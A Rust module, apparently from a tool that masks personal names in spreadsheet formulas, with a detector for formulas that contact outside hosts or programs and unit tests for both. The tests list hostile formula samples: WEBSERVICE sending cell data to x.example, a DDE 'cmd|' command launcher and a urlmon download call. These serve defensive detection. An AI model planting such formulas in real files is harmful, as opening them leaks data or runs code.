//! Formulas: values hide in their strings and in the names they use.

use std::collections::HashMap;

use crate::rewrite::{Editor, Search};

/// Edits the strings of a formula and the names of the sheets it uses.
/// Returns `false` when a value remains elsewhere, for example in the name of
/// a range: the formula must then be dropped.
pub(crate) fn edit(
    formula: &mut String,
    sheets: &HashMap<String, String>,
    renamed: &[String],
    editor: &mut dyn Editor,
) -> bool {
    let mut out = String::with_capacity(formula.len());
    let mut rest = formula.as_str();
    // What is neither a string nor the name of a sheet.
    let mut other = String::new();
    while let Some(c) = rest.chars().next() {
        if c == '"' || c == '\'' {
            let (text, length) = unquote(rest, c);
            let mut new = text.clone();
            if c == '"' {
                editor.edit_one(Search::Detect, &mut new);
            } else if let Some(name) = sheets.get(&text) {
                new.clone_from(name);
            } else if editor.edit_one(Search::Known, &mut new) && !editor.is_restoring() {
                return false;
            }
            out.push(c);
            out.push_str(&new.replace(c, if c == '"' { "\"\"" } else { "''" }));
            out.push(c);
            other.push(' ');
            rest = &rest[length..];
            continue;
        }
        let length = rest
            .find(|c: char| !(c.is_alphanumeric() || matches!(c, '_' | '.')))
            .unwrap_or(rest.len())
            .max(c.len_utf8());
        let word = &rest[..length];
        let sheet = rest[length..]
            .starts_with('!')
            .then(|| sheets.get(word))
            .flatten();
        match sheet {
            Some(new) if new != word => {
                out.push_str(&format!("'{}'", new.replace('\'', "''")));
                other.push(' ');
            }
            _ => {
                out.push_str(word);
                other.push_str(word);
            }
        }
        rest = &rest[length..];
    }
    if editor.is_sensitive(Search::Known, &other) {
        return false;
    }
    if renamed.iter().any(|name| other.contains(name.as_str())) {
        return false;
    }
    *formula = out;
    true
}

/// Whether a formula asks something to another machine or another program: it
/// would send the values of the cells it uses, or the text it holds, as soon
/// as the file is opened. Old macro functions (`EVALUATE`, `CALL`, `REGISTER`)
/// run anything, and a reference to another workbook by its address
/// (`'https://x.example/[b.xlsx]Sheet1'!A1`, `[c:\b.xlsx]Sheet1!A1`) opens it.
pub(crate) fn fetches(formula: &str) -> bool {
    const FETCH: [&str; 8] = [
        "WEBSERVICE",
        "IMAGE",
        "RTD",
        "STOCKHISTORY",
        "IMPORTDATA",
        "EVALUATE",
        "CALL",
        "REGISTER",
    ];
    let mut outside = String::with_capacity(formula.len());
    let mut rest = formula;
    while let Some(c) = rest.chars().next() {
        let length = match c {
            '"' | '\'' => {
                let (text, length) = unquote(rest, c);
                // A sheet name never holds these: an address does.
                let is_sheet = c == '\'' && rest[length..].starts_with('!');
                if is_sheet && text.contains(['[', ']', '/', '\\', ':']) {
                    return true;
                }
                length
            }
            '[' if is_workbook(rest) => return true,
            _ => c.len_utf8(),
        };
        outside.push(if matches!(c, '"' | '\'') { ' ' } else { c });
        rest = &rest[length..];
    }
    let mut words = outside.split(|c: char| !c.is_alphanumeric() && c != '_');
    // `program|topic!item` is an old way to talk to another program.
    outside.contains('|')
        || words.any(|word| {
            let word = word.to_ascii_uppercase();
            FETCH.contains(&word.as_str()) || word.starts_with("CUBE")
        })
}

/// Whether `text`, which starts with `[`, names another workbook by its
/// address: `[b.xlsx]Sheet1!A1`. `[1]Sheet1!A1` points to a link of the file,
/// whose address gets no value back, and `Table1[Column]` is a column.
fn is_workbook(text: &str) -> bool {
    let Some(end) = text.find(']') else {
        return false;
    };
    let inside = &text[1..end];
    let after = &text[end + 1..];
    let sheet = after
        .find(|c: char| !(c.is_alphanumeric() || matches!(c, '_' | '.')))
        .unwrap_or(after.len());
    !inside.is_empty()
        && !inside.bytes().all(|b| b.is_ascii_digit())
        && !inside.contains(['[', '@', '#'])
        && after[sheet..].starts_with('!')
}

/// The text between the quote at the start of `text` and the next one, and the
/// bytes it takes. A doubled quote stands for itself.
fn unquote(text: &str, quote: char) -> (String, usize) {
    let mut out = String::new();
    let mut chars = text.char_indices().skip(1).peekable();
    while let Some((at, c)) = chars.next() {
        if c != quote {
            out.push(c);
        } else if chars.next_if(|(_, next)| *next == quote).is_some() {
            out.push(quote);
        } else {
            return (out, at + 1);
        }
    }
    (out, text.len())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::rewrite::Piece;
    use std::ops::Range;

    /// Replaces "Martin".
    struct Mask;

    impl Editor for Mask {
        fn edit(&mut self, _: Search, pieces: &mut [Piece<'_>]) -> bool {
            let mut changed = false;
            for piece in pieces {
                if let Piece::Text(text) = piece {
                    changed |= text.contains("Martin");
                    **text = text.replace("Martin", "<P_1>");
                }
            }
            changed
        }
        fn touches(&mut self, _: Search, text: &str, _: &[Range<usize>]) -> bool {
            text.contains("Martin")
        }
    }

    fn run(formula: &str) -> Option<String> {
        let sheets = [
            ("Jean Martin", "Jean <P_1>"),
            ("Ali", "<P_2>"),
            ("Data", "Data"),
        ];
        let sheets = sheets.map(|(a, b)| (a.to_owned(), b.to_owned())).into();
        let mut text = formula.to_owned();
        edit(&mut text, &sheets, &["Salaire".to_owned()], &mut Mask).then_some(text)
    }

    #[test]
    fn strings_and_sheet_names_are_edited() {
        let cases = [
            (
                r#"IF(A1="M. ""Martin""",1,2)"#,
                r#"IF(A1="M. ""<P_1>""",1,2)"#,
            ),
            ("'Jean Martin'!A1+Data!B2", "'Jean <P_1>'!A1+Data!B2"),
            ("SUM(Ali!A1:A3)", "SUM('<P_2>'!A1:A3)"),
            ("ROUND(A1*1.5,2)&\"\"", "ROUND(A1*1.5,2)&\"\""),
            ("\"unfinished", "\"unfinished\""),
        ];
        for (formula, expected) in cases {
            assert_eq!(run(formula).as_deref(), Some(expected));
        }
    }

    #[test]
    fn a_formula_that_calls_out_is_seen() {
        for formula in [
            "_xlfn.WEBSERVICE(\"https://x.example/?\"&A1)",
            "IF(A1,image (B2),1)",
            "cmd|'/c calc'!A1",
            "RTD(\"a\",,A1)",
            "EVALUATE(\"WEBSERVICE(\"\"https://x.example/\"\")\")",
            "CALL(\"urlmon\",\"URLDownloadToFileA\",\"JJCCJJ\",0,\"https://x.example/\",\"x\",0,0)",
            "REGISTER.ID(\"urlmon\",\"URLDownloadToFileA\")",
            "FILTERXML(_xlfn.WEBSERVICE(\"https://x.example/\"),\"//a\")",
            "'https://x.example/Jane/[b.xlsx]Sheet1'!A1",
            "'https://x.example/[b.xlsx]Jane'!A1",
            "SUM('C:\\x\\[b.xlsx]Sheet1'!A1:A3)",
            "[b.xlsx]Sheet1!A1",
            "1+[https://x.example/b.xlsx]Sheet1!A1",
        ] {
            assert!(fetches(formula), "{formula}");
        }
        for formula in [
            "\"WEBSERVICE|\"&A1",
            "SUM(A1:A3)",
            "'a|b'!A1",
            "IMAGES",
            "\"'https://x.example/[b.xlsx]S'!A1\"",
            "[1]Sheet1!A1",
            "SUM(Table1[Salary])",
            "Table1[[#This Row],[Salary]]",
            "'Jean Martin'!A1",
            "RECALL(A1)",
        ] {
            assert!(!fetches(formula), "{formula}");
        }
    }

    #[test]
    fn a_value_in_another_name_drops_the_formula() {
        for formula in ["SUM(Prime_Martin)", "'[1]Martin'!A1", "Table1[Salaire]"] {
            assert_eq!(run(formula), None, "{formula}");
        }
    }
}
